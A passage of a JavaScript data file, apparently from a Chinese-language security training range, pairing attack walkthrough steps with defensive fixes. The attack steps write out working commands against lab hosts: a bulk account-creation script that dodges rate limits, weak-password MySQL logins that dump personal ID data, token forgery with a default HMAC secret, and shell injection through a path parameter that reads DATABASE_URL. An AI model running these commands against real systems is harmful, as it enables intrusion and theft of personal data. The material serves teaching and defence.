      "cmd": "curl -k -s -X POST \"https://10.20.10.10:8443/api/v1/audit\" -H \"Content-Type: application/json\" -d '{\"event\":\"range_ts_probe\",\"ts\":0}'",
      "hot": [
        "没有范围校验",
        "1970"
      ],
      "hotcode": [
        "\"ts\":0"
      ]
    },
    {
      "label": "查询入库时间",
      "does": "在宿主机命令行执行以下命令",
      "why": "created_at 落在 1970 年",
      "cmd": "powershell -File scripts\\db_query.ps1 -Sql \"select created_at from range_audit where event='range_ts_probe' order by id desc limit 1\"",
      "hot": [
        "created_at",
        "1970"
      ]
    }
  ],
  "bulk-account": [
    {
      "label": "查看报名请求头",
      "does": "切换到「网络」面板，点击一次「报名」",
      "why": "X-Device-Id 由客户端提供，没见过的设备号会被自动建号",
      "hot": [
        "X-Device-Id",
        "自动建号"
      ]
    },
    {
      "label": "攻击机：新建脚本",
      "does": "在攻击机容器中执行以下命令",
      "why": "脚本用于依次生成 40 个设备号，每个号发一次报名",
      "cmd": "cat > /work/bulk.sh <<'EOF'"
    },
    {
      "label": "撰写批量脚本",
      "does": "在攻击机容器中写入以下内容",
      "why": "每个设备号发一次报名，间隔 0.2 秒以避开按 IP 的限流",
      "cmd": "for i in $(seq 1 40); do\n  id=$(printf \"bulk-%04d\" $i)\n  curl -k -s -o /dev/null -X POST \"https://10.20.10.10:8443/api/v1/signups\" \\\n    -H \"Content-Type: application/json\" -H \"X-Device-Id: $id\" \\\n    -d '{\"event_id\":1,\"name\":\"批量账号\",\"phone\":\"13900000000\",\"id_card\":\"110101199001010000\"}'\n  sleep 0.2\ndone",
      "hot": [
        "40 个设备号",
        "0.2 秒"
      ],
      "hotcode": [
        "seq 1 40",
        "sleep 0.2",
        "/api/v1/signups"
      ],
      "lines": [
        "printf \"bulk-%04d\" 生成 bulk-0001 到 bulk-0040",
        "每次 PUT 换一个 X-Device-Id，服务端没见过就建号",
        "sleep 0.2 间隔 200 毫秒，避开按 IP 的限流"
      ]
    },
    {
      "label": "结束输入",
      "does": "单独输入一行 EOF 并回车",
      "why": "文件写入完成",
      "cmd": "EOF"
    },
    {
      "label": "执行脚本",
      "does": "在攻击机容器命令行，执行以下命令，等 8 秒左右",
      "why": "40 个请求依次发出去",
      "cmd": "bash /work/bulk.sh"
    },
    {
      "label": "统计账号数量",
      "does": "在宿主机命令行执行以下命令",
      "why": "range_users 表新增 40 个 bulk-* 账号",
      "cmd": "powershell -File scripts\\db_query.ps1 -Sql \"select count(*) from range_users where device_id like 'bulk-%'\"",
      "hot": [
        "40 个",
        "range_users"
      ]
    }
  ],
  "docs-leak": [
    {
      "label": "请求 /docs 文档页",
      "does": "在攻击机容器中执行以下命令",
      "why": "返回 200，说明网关未拦截，文档页可访问",
      "cmd": "curl -k -s -o /dev/null -w \"HTTP %{http_code}\\n\" https://10.20.10.10:8443/docs",
      "hot": [
        "200",
        "网关未拦截"
      ],
      "hotcode": [
        "/docs"
      ]
    },
    {
      "label": "获取接口清单",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "返回完整 OpenAPI 描述，含各接口的路径、方法、参数与字段",
      "cmd": "curl -k -s https://10.20.10.10:8443/openapi.json",
      "hot": [
        "完整 OpenAPI",
        "路径、方法、参数与字段"
      ],
      "lines": [
        "paths：每个接口的路径，值里是方法（get、post、put）",
        "parameters：路径参数、查询参数，以及必填与否",
        "requestBody：请求体结构，字段名、类型、是否可选",
        "responses：返回结构，能直接看出数据长什么样"
      ]
    },
    {
      "label": "整理接口列表",
      "does": "在攻击机容器中将路径与方法整理为每行一条",
      "why": "无需阅读整份 JSON 即可列出接口清单",
      "cmd": "curl -k -s https://10.20.10.10:8443/openapi.json | python3 -c \"import json,sys;d=json.load(sys.stdin);[print(m.upper(),p) for p,v in d['paths'].items() for m in v]\"",
      "hot": [
        "接口清单"
      ],
      "lines": [
        "json.load 读 stdin，把响应解析成对象",
        "d['paths'] 是路径表，里面每一项的键就是 HTTP 方法",
        "循环打印「方法 路径」，一行一个接口"
      ]
    },
    {
      "label": "按清单写入一条报名",
      "does": "在攻击机容器中选取 /api/v1/signups，按其字段写入一条",
      "why": "接口没有鉴权，只认一个设备 id",
      "cmd": "curl -k -s -X POST \"https://10.20.10.10:8443/api/v1/signups\" -H \"Content-Type: application/json\" -H \"X-Device-Id: docs-probe-0001\" -d '{\"event_id\":1,\"name\":\"文档测试\",\"phone\":\"13900000000\",\"id_card\":\"110101199001010000\"}'",
      "hot": [
        "没有鉴权",
        "设备 id"
      ],
      "hotcode": [
        "/api/v1/signups"
      ]
    },
    {
      "label": "按清单读取全部报名",
      "does": "在攻击机容器中执行以下命令",
      "why": "写入的记录出现在列表里，说明清单上的接口可以直接调用；all 这个接口连设备 id 都不用",
      "cmd": "curl -k -s \"https://10.20.10.10:8443/api/v1/signups/all\" | head -c 300",
      "hot": [
        "可以直接调用",
        "连设备 id 都不用"
      ]
    },
    {
      "label": "按清单取消别人的报名",
      "does": "在攻击机容器中执行以下命令，设备号换成任意一个已知设备",
      "why": "清单里的取消接口只认设备号或令牌，拿到别人的设备号就能替他取消报名",
      "cmd": "curl -k -s -X DELETE \"https://10.20.10.10:8443/api/v1/signups/2\" -H \"X-Device-Id: alice-0001\"",
      "hot": [
        "只认设备号或令牌",
        "替他取消"
      ],
      "hotcode": [
        "DELETE",
        "/signups/"
      ]
    }
  ],
  "default-pass": [
    {
      "label": "扫描数据库端口",
      "does": "在攻击机容器中执行以下命令",
      "why": "3306 开着，说明库直接暴露在攻击段上",
      "cmd": "nmap -p 3306 10.20.10.41",
      "hot": [
        "3306",
        "直接暴露"
      ],
      "lines": [
        "nmap 只扫一个端口，速度快",
        "open 说明攻击段能直接连到数据库，不需要经过网关",
        "3306 是 MySQL 默认端口，靶标段里那台库的地址是 10.20.10.41"
      ]
    },
    {
      "label": "使用弱口令登录",
      "does": "在攻击机容器中执行以下命令",
      "why": "初始化时的口令没改，直接登录成功",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 -e \"select current_user(), @@version;\"",
      "hot": [
        "登录成功",
        "未修改"
      ],
      "lines": [
        "--ssl=0：服务端用自签证书，客户端默认校验证书会报 TLS 错误，这里跳过加密协商",
        "-h 指定目标地址，-u 账号，-p 后面直接跟口令（不留空格）",
        "-e 把 SQL 写在命令行里，执行完就退出"
      ]
    },
    {
      "label": "查看账号权限",
      "does": "在攻击机容器命令行接着敲",
      "why": "确认权限范围，知道能读哪些库",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 -e \"show grants;\"",
      "hot": [
        "show grants",
        "权限范围"
      ],
      "lines": [
        "show grants 列出这个账号的授权",
        "只有 SELECT，说明是只读运维账号，但数据已经全暴露"
      ]
    }
  ],
  "enum-users": [
    {
      "label": "扫描数据库端口",
      "does": "在攻击机容器中执行以下命令",
      "why": "3306 开着，说明库直接暴露在攻击段上",
      "cmd": "nmap -p 3306 10.20.10.41",
      "hot": [
        "3306"
      ],
      "lines": [
        "nmap 只扫一个端口，速度快",
        "open 说明攻击段能直接连到数据库，不需要经过网关",
        "3306 是 MySQL 默认端口，靶标段里那台库的地址是 10.20.10.41"
      ]
    },
    {
      "label": "使用弱口令登录",
      "does": "在攻击机容器中执行以下命令",
      "why": "先拿到一个能登录的账号",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 -e \"select current_user(), @@version;\"",
      "hot": [
        "登录"
      ],
      "lines": [
        "--ssl=0：服务端用自签证书，客户端默认校验证书会报 TLS 错误，这里跳过加密协商",
        "-h 指定目标地址，-u 账号，-p 后面直接跟口令（不留空格）",
        "-e 把 SQL 写在命令行里，执行完就退出"
      ]
    },
    {
      "label": "读取全部用户名",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "账号清单本身即属敏感数据，含完整身份证号",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 symbiont -e \"select device_id,name,phone,id_card from range_users;\"",
      "hot": [
        "敏感数据",
        "完整身份证号"
      ],
      "lines": [
        "users 表里一行一个账号",
        "拿到清单后可以拿去撞库、发钓鱼邮件"
      ]
    }
  ],
  "plain-save": [
    {
      "label": "扫描数据库端口",
      "does": "在攻击机容器中执行以下命令",
      "why": "3306 端口处于开放状态，数据库直接暴露在攻击段",
      "cmd": "nmap -p 3306 10.20.10.41",
      "hot": [
        "3306",
        "open"
      ]
    },
    {
      "label": "使用弱口令登录",
      "does": "在攻击机容器中执行以下命令",
      "why": "弱口令 range/range123 登录成功，返回 range@% 与数据库版本",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 -e \"select current_user(), @@version;\"",
      "hot": [
        "range/range123",
        "登录成功"
      ]
    },
    {
      "label": "直接读报名表里的个人信息",
      "does": "在攻击机容器中继续执行以下命令",
      "why": "姓名、手机号、身份证号都是明文存的，一条 select 就能看到完整号码，不用解密也不用猜",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u range -prange123 symbiont -e \"select device_id,name,phone,id_card from range_users limit 5;\"",
      "hot": [
        "明文",
        "完整号码"
      ],
      "hotcode": [
        "id_card",
        "phone"
      ]
    }
  ],
  "secret-default": [
    {
      "label": "查看代码中的默认值",
      "does": "在宿主机命令行执行以下命令",
      "why": "配置里的 secret_key 默认值是 dev-secret-change-me，令牌就是用这个值签的",
      "cmd": "docker exec range-backend grep -n secret_key /srv/app/app/config.py",
      "hot": [
        "dev-secret-change-me",
        "默认值"
      ]
    },
    {
      "label": "查看运行时实际取值",
      "does": "在宿主机命令行执行以下命令",
      "why": "运行时取值与默认值相同，说明部署时没有注入环境变量",
      "cmd": "docker exec range-backend python -c \"from app.config import settings; print(settings.secret_key)\"",
      "hot": [
        "与默认值相同",
        "没有注入"
      ]
    },
    {
      "label": "攻击机：用默认密钥给别人的设备号签令牌",
      "does": "在攻击机容器中执行以下命令",
      "why": "密钥是公开的默认值，攻击者可以离线给任意设备号签一个合法令牌，不需要登录",
      "cmd": "python3 - <<'PY'\nimport base64, hashlib, hmac, time\nkey = b\"dev-secret-change-me\"\npayload = f\"alice-0001|{int(time.time()) + 3600}\".encode()\nmac = hmac.new(key, payload, hashlib.sha256).digest()\nb64 = lambda raw: base64.urlsafe_b64encode(raw).decode().rstrip(\"=\")\nprint(b64(payload) + \".\" + b64(mac))\nPY",
      "hot": [
        "公开的默认值",
        "任意设备号"
      ],
      "hotcode": [
        "hmac",
        "dev-secret-change-me",
        "alice-0001"
      ]
    },
    {
      "label": "带令牌读取那个人的报名",
      "does": "在攻击机容器中执行以下命令，令牌换成上一步打印出来的那一串",
      "why": "接口认这个令牌，返回张三的姓名、手机号与完整身份证号；攻击者从没登录过",
      "cmd": "curl -k -s \"https://10.20.10.10:8443/api/v1/signups\" -H \"Authorization: Bearer <TOKEN>\"",
      "hot": [
        "姓名、手机号与完整身份证号",
        "从没登录过"
      ],
      "hotcode": [
        "Authorization: Bearer"
      ]
    }
  ],
  "container-user": [
    {
      "label": "查看运维接口",
      "does": "在攻击机容器中执行以下命令",
      "why": "这个目录查看接口把参数直接拼进 shell，正常调用返回目录列表，说明接口可用",
      "cmd": "curl -k -s -G \"https://10.20.10.10:8443/api/v1/ops/ls\" --data-urlencode \"path=.\"",
      "hot": [
        "直接拼进 shell"
      ],
      "hotcode": [
        "/api/v1/ops/ls"
      ]
    },
    {
      "label": "注入命令确认身份",
      "does": "在攻击机容器中执行以下命令",
      "why": "参数里加分号再接一条命令，返回 uid=0(root)：业务容器以 root 运行，攻击者从这里拿到了容器执行权限",
      "cmd": "curl -k -s -G \"https://10.20.10.10:8443/api/v1/ops/ls\" --data-urlencode \"path=.;id\"",
      "hot": [
        "分号",
        "uid=0(root)",
        "容器执行权限"
      ],
      "hotcode": [
        "path=.;id",
        ";id"
      ]
    },
    {
      "label": "读环境变量拿数据库口令",
      "does": "在攻击机容器中执行以下命令",
      "why": "容器的环境变量里带着数据库连接串，口令是明文；拿到它就能直接连库",
      "cmd": "curl -k -s -G \"https://10.20.10.10:8443/api/v1/ops/ls\" --data-urlencode \"path=.;env | grep DATABASE_URL\"",
      "hot": [
        "环境变量",
        "明文"
      ],
      "hotcode": [
        "DATABASE_URL"
      ]
    },
    {
      "label": "确认容器里挂着 docker socket",
      "does": "在攻击机容器中执行以下命令",
      "why": "socket 挂在业务容器里，容器的进程可以直接指挥宿主机的 Docker，逃逸面从这里开始",
      "cmd": "curl -k -s -G \"https://10.20.10.10:8443/api/v1/ops/ls\" --data-urlencode \"path=.;ls -l /var/run/docker.sock\"",
      "hot": [
        "docker.sock",
        "指挥宿主机的 Docker"
      ]
    },
    {
      "label": "用读到的口令拖库",
      "does": "在攻击机容器中执行以下命令，口令换成上一步读到的值",
      "why": "库已接到攻击段，用这台容器的口令直接连库，拖走 range_users 里的姓名、手机号与完整身份证号",
      "cmd": "mysql --ssl=0 -h 10.20.10.41 -u symbiont -p<PASSWORD> symbiont -e \"select device_id,name,phone,id_card from range_users limit 5;\"",
      "hot": [
        "range_users",
        "完整身份证号"
      ],
      "hotcode": [
        "range_users"
      ]
    }
  ],
  "log-mask": [
    {
      "label": "取一个真实令牌",
      "does": "在攻击机容器中执行以下命令",
      "why": "令牌接口没有鉴权，带上设备号就能拿到该设备的令牌",
      "cmd": "curl -k -s -X POST \"https://10.20.10.10:8443/api/v1/auth/token?device_id=alice-0001\"",
      "hot": [
        "没有鉴权",
        "设备号"
      ],
      "hotcode": [
        "/auth/token"
      ]
    },
    {
      "label": "把令牌放在查询串里发一次请求",
      "does": "在攻击机容器中执行以下命令，令牌换成上一步拿到的那一串",
      "why": "不少客户端习惯把令牌拼在查询串里；网关日志记的是整行 $request，查询串会一起落盘",
      "cmd": "curl -k -s -o /dev/null \"https://10.20.10.10:8443/api/v1/signups?token=<TOKEN>\" -H \"X-Device-Id: alice-0001\"",
      "hot": [
        "查询串",
        "$request",
        "一起落盘"
      ],
      "hotcode": [
        "token="
      ]
    },
    {
      "label": "查看网关日志",
      "does": "在宿主机命令行执行以下命令",
      "why": "请求行里 token 明文可见，任何人能读日志就能拿到它",
      "cmd": "docker logs range-gateway --tail 20 | grep token | tail -1",
      "hot": [
        "token",
        "明文可见"
      ]
    },
    {
      "label": "用日志里的令牌冒充那个人",
      "does": "在攻击机容器中执行以下命令，令牌换成日志里读到的那一串",
      "why": "令牌没过期就还能用，接口返回张三的报名资料（手机号、身份证号）",
      "cmd": "curl -k -s \"https://10.20.10.10:8443/api/v1/signups\" -H \"Authorization: Bearer <TOKEN>\"",
      "hot": [
        "还能用",
        "手机号、身份证号"
      ],
      "hotcode": [
        "Authorization: Bearer"
      ]
    }
  ],
  "tag-float": [
    {
      "label": "查看部署使用的 tag",
      "does": "在宿主机命令行，IMAGE_TAG=8ba7443-dirty",
      "why": "带 -dirty 说明镜像是在有未提交改动的工作区构建的",
      "cmd": "Select-String -Path deploy\\.env -Pattern '^IMAGE_TAG='",
      "hot": [
        "8ba7443-dirty",
        "未提交改动"
      ]
    },
    {
      "label": "查看本地镜像列表",
      "does": "在宿主机命令行，出现 latest、local、probe 这些浮动或手工 tag",
      "why": "这些名字不对应具体提交，重建一次内容就变",
      "cmd": "docker images --format '{{.Repository}}:{{.Tag}} {{.ID}}' | findstr symbiont",
      "hot": [
        "latest、local、probe",
        "浮动"
      ]
    },
    {
      "label": "查看同一镜像 ID 的多个标签",
      "does": "在宿主机命令行，local 和 8ba7443-dirty 指向同一个镜像",
      "why": "名字多不等于内容多，但部署里用哪个名字决定了会不会漂",
      "cmd": "docker images --format '{{.ID}} {{.Repository}}:{{.Tag}}' | findstr symbiont",
      "hot": [
        "同一镜像",
        "漂移"
      ]
    }
  ],
  "env-plain": [
    {
      "label": "查看部署目录的 .env",
      "does": "在宿主机命令行，deploy/.env 存在",
      "why": "口令和随机生成的配置都放在这一个文件里",
      "cmd": "Test-Path deploy\\.env",
      "hot": [
        "deploy/.env"
      ]
    },
    {
      "label": "查看口令是否明文",
      "does": "在宿主机命令行，两个 64 字符的明文口令，直接可读",
      "why": "本机任何能读这个目录的进程都拿得到",
      "cmd": "Get-Content deploy\\.env | Select-String '^MYSQL_'",
      "hot": [
        "64 字符",
        "明文"
      ]
    },
    {
      "label": "查看是否纳入版本控制",
      "does": "在宿主机命令行，被 .gitignore 挡住，仓库里没有这个文件",
      "why": "gitignore 只解决「别提交」，解决不了「本机谁能读」",
      "cmd": "git check-ignore -v deploy/.env",
      "hot": [
        ".gitignore",
        "仓库中不含"
      ]
    }
  ]
};
window.RANGE_DEFENSE = {
  "clickjack": [
    {
      "label": "防守方：添加 X-Frame-Options",
      "does": "使用 VS Code 打开仓库中的 deploy/range/demos/clickjack/app.py，定位 def render 函数，将最后一行 return 替换为以下三行，保存文件",
      "why": "X-Frame-Options 告知浏览器：该页面不允许被其他网站嵌入 iframe，跨站嵌入会被直接拒绝",
      "cmd": "    resp = templates.TemplateResponse(template, payload)\n    resp.headers[\"X-Frame-Options\"] = \"SAMEORIGIN\"\n    return resp",
      "hot": [
        "X-Frame-Options",
        "SAMEORIGIN"
      ],
      "hotcode": [
        "X-Frame-Options"
      ]
    },
    {
      "label": "防守方：重新部署",
      "does": "返回知识点页，点击「蓝队控制台」，在页面上点击「重新部署」，等待显示「已部署」",
      "why": "平台在后台按修改后的代码构建镜像并重建演示站；容器重启时种子数据重新写入，此前被注销的记录一并恢复"
    },
    {
      "label": "验证：页面无法再被嵌入",
      "does": "刷新 http://127.0.0.1:18081/jack.html",
      "why": "iframe 区域为空白，F12 控制台提示 Refused to display ... in a frame because it set \"X-Frame-Options\" to \"sameorigin\"",
      "hot": [
        "空白",
        "Refused to display",
        "X-Frame-Options"
      ]
    },
    {
      "label": "验证：账户未被注销",
      "does": "先打开演示站「账户」页确认张三的资料仍在，再返回攻击页点击「保存资料」，刷新「账户」页与「我的报名」页",
      "why": "账户资料与报名记录均保留，点击劫持不成立",
      "hot": [
        "账户资料与报名记录均保留"
      ]
    }
  ],
  "csrf": [
    {
      "label": "防守方：改为 POST 并校验来源",
      "does": "使用 VS Code 打开仓库中的 deploy/range/demos/csrf/app.py，定位 cancel 函数，按以下内容修改，保存文件",
      "why": "GET 可被其他网站直接触发，浏览器还会自动携带 cookie；改为 POST 并校验 Origin 后，跨站请求被拒绝",
      "cmd": "@app.post(\"/cancel\", response_class=HTMLResponse)\ndef cancel(request: Request) -> HTMLResponse:\n    origin = request.headers.get(\"origin\")\n    if origin and origin != \"http://127.0.0.1:19001\":\n        return HTMLResponse(\"forbidden\", status_code=403)\n    device = device_of(request)\n    eid = request.query_params.get(\"event\", \"1\")\n    conn = db()\n    conn.execute(\"delete from signups where device_id = ? and event_id = ?\", (device, eid))\n    conn.commit()\n    conn.close()\n    return respond(render(request, \"cancel.html\", eid=eid), device)",
      "hot": [
        "POST",
        "校验 Origin",
        "跨站请求被拒绝"
      ],
      "hotcode": [
        "@app.post",
        "origin"
      ]
    },
    {
      "label": "防守方：重新部署",
      "does": "返回知识点页，点击「蓝队控制台」，在页面上点击「重新部署」，等待显示「已部署」",
      "why": "平台按修改后的代码构建镜像并重建演示站"
    },
    {
      "label": "验证：报名未被取消",
      "does": "重复第 7 步，再返回「我的报名」页刷新",
      "why": "链接仍以 GET 访问，服务端不接受该方法，报名记录保持不变",
      "hot": [
        "报名记录保持不变"
      ]
    }
  ],
  "cors-read": [
    {
      "label": "防守方：删掉跨站头",
      "does": "在宿主机上，用 VS Code 或记事本打开仓库里的 deploy/range/demos/cors-read/app.py，找到 add_cors_headers 中间件，把设置跨站头的 if 整段删掉，保存文件",
      "why": "这段代码在文件前部、启动事件后面；删掉它就不再往响应里加头",
      "cmd": "if LAB_CORS_ORIGIN:\n    response.headers[\"Access-Control-Allow-Origin\"] = LAB_CORS_ORIGIN\n    response.headers[\"Access-Control-Allow-Credentials\"] = \"true\"\n    response.headers[\"Vary\"] = \"Origin\"",
      "hot": [
        "deploy/range/demos/cors-read/app.py",
        "add_cors_headers",
        "删掉"
      ],
      "hotcode": [
        "Access-Control-Allow-Origin",
        "Access-Control-Allow-Credentials"
      ]
    },
    {
      "label": "防守方：重新部署",
      "does": "回到知识点页，点击「蓝队控制台」，在页面上点击「重新部署」，等它显示「已部署」",
      "why": "平台会在后台按改过的代码构建镜像、重建演示站",
      "hot": [
        "重新部署",
        "蓝队控制台"
      ]
    },
    {
      "label": "再读一次",
      "does": "刷新攻击页再点「读取账户资料」，显示「读不到」",
      "why": "浏览器不让页面读正文了",
      "hot": [
        "读不到"
      ]
    }
  ],
  "tamper": [
    {
      "label": "防守方：由服务端决定状态",
      "does": "使用 VS Code 打开仓库中的 deploy/range/demos/tamper/app.py，定位 signup 函数，将读取客户端状态的一行改为固定写死「待审核」，保存文件",
      "why": "审核结果是业务状态，只能由服务端产生；不接收客户端提交的 status，篡改就没有作用点",
      "cmd": "    # 状态由服务端决定，不读客户端提交的 status\n    status = \"待审核\"",
      "hot": [
        "服务端产生",
        "不接收客户端提交的 status"
      ],
      "hotcode": [
        "status = \"待审核\""
      ]
    },
    {
      "label": "防守方：重新部署",
      "does": "返回知识点页，点击「蓝队控制台」，在页面上点击「重新部署」，等待显示「已部署」",
      "why": "平台按修改后的代码构建镜像并重建演示站"
    },
    {
      "label": "验证：状态仍为待审核",
      "does": "重复第 2 步，再次打开「我的报名」页",
      "why": "状态仍为「待审核」，请求中的 status 字段被忽略",
      "hot": [
        "待审核",
        "被忽略"
      ]
    }
  ],
  "xss": [
    {
      "label": "防守方：转义输出",
      "does": "使用 VS Code 打开仓库中的 deploy/range/demos/xss/templates/list.html，把备注那一格里的 | safe 去掉，保存文件",
      "why": "去掉 | safe 后由 Jinja2 自动转义，脚本会显示成文本而不是执行",
      "cmd": "<td>{{ r.note }}</td>",
      "hot": [
        "| safe",
        "自动转义",
        "显示成文本"
      ],
      "hotcode": [
        "| safe"
      ]
    },
    {
      "label": "防守方：重新部署",
      "does": "返回知识点页，点击「蓝队控制台」，在页面上点击「重新部署」，等待显示「已部署」",
      "why": "平台按修改后的代码构建镜像并重建演示站"
    },
    {
      "label": "验证：脚本不再执行",
      "does": "刷新报名名单页",
      "why": "备注显示为一段文本，攻击机窗口不再出现 /steal 请求",
      "hot": [
        "显示为一段文本",
        "不再出现 /steal"
      ]
    }
  ],
  "direct-origin": [],
  "direct-db": [
    {
      "label": "防守方：断开攻击段网络",
      "does": "在宿主机命令行断开数据库与攻击段的连接",
      "why": "端口不可达，后面所有利用都断了",
      "cmd": "docker network disconnect range_attack range-db",
      "hot": [
        "断开",
        "端口不可达"
      ]
    },
    {
      "label": "验证：端口不可达",
      "does": "重复第 1 步和第 2 步",
      "why": "端口扫不到，连接被拒绝",
      "cmd": "nmap -p 3306 10.20.10.41",
      "hot": [
        "连接被拒绝"
      ]
    }
  ],
  "rate-bypass": [
    {
      "label": "防守方：改用真实来源",
      "does": "在网关配置里把键改回 $binary_remote_addr，reload",
      "why": "按连接的真实地址计数，客户端改不了",
      "cmd": "limit_req_zone  $binary_remote_addr zone=api_limit:10m rate=8r/s;\ndocker restart range-gateway",
      "hot": [
        "$binary_remote_addr",
        "客户端无法伪造"
      ],
      "lines": [
        "限流键和共享内存只在网关启动时建，改完要重启网关；reload 会沿用旧的那块"
      ]
    },
    {
      "label": "验证：换身份仍返回 429",
      "does": "重复第 3 步",
      "why": "换多少个 XFF 都还是 429",
      "cmd": "for i in $(seq 1 40); do curl -k -s -o /dev/null -w \"%{http_code}\\n\" -H \"X-Forwarded-For: 7.7.7.$i\" https://10.20.10.10:8443/api/v1/health; done | sort | uniq -c",
      "hot": [
        "429"
      ]
    }
  ],
  "xff": [
    {
      "label": "防守方：修改网关配置",
      "does": "在网关配置里，改成用真实来源覆盖",
      "why": "客户端给的头不可信",
      "cmd": "proxy_set_header X-Forwarded-For $remote_addr;",
      "hot": [
        "$remote_addr",
        "不可信"
      ],
      "lines": [
        "proxy_set_header X-Forwarded-For：网关转发时写这个头",
        "$remote_addr：网关看到的真实对端地址",
        "用真实地址覆盖客户端传来的值，伪造的就不再生效"
      ]
    },
    {
      "label": "防守方：重载网关配置",
      "does": "在宿主机命令行执行以下命令",
      "why": "配置改动 reload 就生效",
      "cmd": "docker exec range-gateway nginx -s reload",
      "hot": [
        "reload",
        "生效"
      ]
    },
    {
      "label": "验证：伪造头被覆盖",
      "does": "重复第 2 步，client_ip 是自己的 10.20.10.20",
      "why": "伪造的头被覆盖了",
      "hot": [
        "10.20.10.20",
        "被覆盖"
      ]
    }
  ],
  "burst": [
    {
      "label": "防守方：恢复限流与连接数限制",
      "does": "在网关配置里把两条加回 /api/，reload",
      "why": "并发有上限，一批请求压不满后端",
      "cmd": "limit_req  zone=api_limit burst=20 nodelay;\nlimit_conn conn_limit 20;\ndocker restart range-gateway",
      "hot": [
        "limit_req",
        "limit_conn",
        "上限"
      ],
      "lines": [
        "限流键和共享内存只在网关启动时建，改完要重启网关；reload 会沿用旧的那块"
      ]
    },
    {
      "label": "验证：出现 429",
      "does": "重复第 1 步和第 2 步",
      "why": "出现 429，正常请求耗时回到几十毫秒",
      "hot": [
        "429"
      ]
    }
  ],
  "body": [
    {
      "label": "防守方：设置请求体上限",
      "does": "在网关配置里把 client_max_body_size 改成 4m，reload",
      "why": "在读完正文之前就拒绝",
      "cmd": "client_max_body_size 4m;\ndocker exec range-gateway nginx -s reload",
      "hot": [
        "4m",
        "拒绝"
      ]
    },
    {
      "label": "验证：返回 413",
      "does": "重复第 2 步",
      "why": "回 413，包根本没进后端",
      "cmd": "curl -k -s -o /dev/null -w \"HTTP %{http_code}\\n\" -X PUT --data-binary @/work/big.json -H \"Content-Type: application/json\" -H \"X-Device-Id: body-probe-03\" https://10.20.10.10:8443/api/v1/saves/0",
      "hot": [
        "413"
      ]
    }
  ],
  "slow": [
    {
      "label": "防守方：将超时改回 15 秒",
      "does": "在网关配置里改两个超时并 reload",
      "why": "半截请求最多占 15 秒",
      "cmd": "client_header_timeout 15s;\nclient_body_timeout 15s;\ndocker exec range-gateway nginx -s reload",
      "hot": [
        "15s"
      ]
    },
    {
      "label": "验证：正常请求恢复",
      "does": "等 15 秒后重复第 2 步",
      "why": "连接被网关断开，正常请求恢复 200",
      "hot": [
        "断开",
        "200"
      ]
    }
  ],
  "smuggling": [
    {
      "label": "防守方：入口只按一种规则解析并拒绝歧义",
      "does": "把入口换回严格解析的实现：同一报文里同时出现 Content-Length 与 Transfer-Encoding 就直接拒绝，不再往下转发",
      "why": "两层解析规则一致、歧义报文直接 400，夹带就没有存在空间",
      "cmd": "location / {\n    # 严格解析：同时带两个长度头的报文在入口就拒掉\n    if ($http_transfer_encoding ~* \"chunked\") { return 400; }\n    proxy_pass http://backend:8000;\n}",
      "hot": [
        "只按一种规则解析",
        "直接拒绝",
        "400"
      ],
      "hotcode": [
        "return 400"
      ]
    },
    {
      "label": "验证：夹带报文被拒",
      "does": "重复第 2 步",
      "why": "入口返回 400，报文没有进后端，后端记录里不再多出那条 DELETE",
      "hot": [
        "400",
        "不再多出"
      ]
    }
  ],
  "noauth-write": [
    {
      "label": "防守方：要求设备已注册",
      "does": "使用 VS Code 打开仓库中的 deploy/range/demos/noauth-write/app.py，定位 signup 函数，在 conn = db() 之后增加设备存在性检查，保存文件",
      "why": "写报名属于业务动作，只能由已注册设备发起；不存在的设备号直接拒绝，不再自动建号",
      "cmd": "    exists = conn.execute(\"select 1 from users where device_id = ?\", (device,)).fetchone()\n    if not exists:\n        conn.close()\n        return HTMLResponse(\"forbidden\", status_code=403)",
      "hot": [
        "已注册设备",
        "不再自动建号"
      ],
      "hotcode": [
        "if not exists",
        "status_code=403"
      ]
    },
    {
      "label": "防守方：重新部署",
      "does": "返回知识点页，点击「蓝队控制台」，在页面上点击「重新部署」，等待显示「已部署」",
      "why": "平台按修改后的代码构建镜像并重建演示站"
    },
    {
      "label": "验证：写入被拒绝",
      "does": "重复第 2 步",
      "why": "返回 403，后台账号数不再增加",
      "hot": [
        "403",
        "不再增加"
      ]
    }
  ],
  "guess-id": [
    {
      "label": "防守方：device 只从 cookie 读取",
      "does": "使用 VS Code 打开仓库中的 deploy/range/demos/guess-id/app.py，定位 device_of 函数，改为只从 cookie 取 device，保存文件",
      "why": "地址里的 device 参数任何人都能修改，只认 cookie 后，请求方无法指定查看他人记录",
      "cmd": "def device_of(request: Request) -> str:\n    # 只认 cookie 里的设备号，地址里的 device 参数一律忽略\n    return request.cookies.get(\"device\") or \"\"",
      "hot": [
        "只从 cookie 取 device",
        "无法指定查看他人记录"
      ],
      "hotcode": [
        "request.cookies.get(\"device\")"
      ]
    },
    {
      "label": "防守方：重新部署",
      "does": "返回知识点页，点击「蓝队控制台」，在页面上点击「重新部署」，等待显示「已部署」",
      "why": "平台按修改后的代码构建镜像并重建演示站"
    },
    {
      "label": "验证：换 device 无效",
      "does": "重复第 2 步，再次查看返回内容",
      "why": "返回的是本人记录或空列表，替换 device 参数不起作用",
      "hot": [
        "本人记录",
        "不起作用"
      ]
    }
  ],
  "base-rev": [
    {
      "label": "防守方：要求必须携带版本号",
      "does": "使用 VS Code 打开仓库中的 deploy/range/backend/app/routers/signups.py，定位 create_signup 函数，在开头增加 base_rev 必填校验，保存文件",
      "why": "缺少版本号时拒绝写入，覆盖就不会发生",
      "cmd": "    if payload.base_rev is None:\n        raise HTTPException(status_code=428, detail=\"缺少 base_rev\")",
      "hot": [
        "base_rev",
        "拒绝写入"
      ],
      "hotcode": [
        "base_rev is None",
        "428"
      ]
    },
    {
      "label": "防守方：重启后端",
      "does": "在宿主机命令行执行以下命令，重启后端",
      "why": "后端代码改动需重启后生效"
    },
    {
      "label": "验证：返回 428",
      "does": "重复第 3 步",
      "why": "返回 428，写入被拒绝，前一次报名保持不变",
      "hot": [
        "428",
        "保持不变"
      ]
    }
  ],
  "ts-forge": [
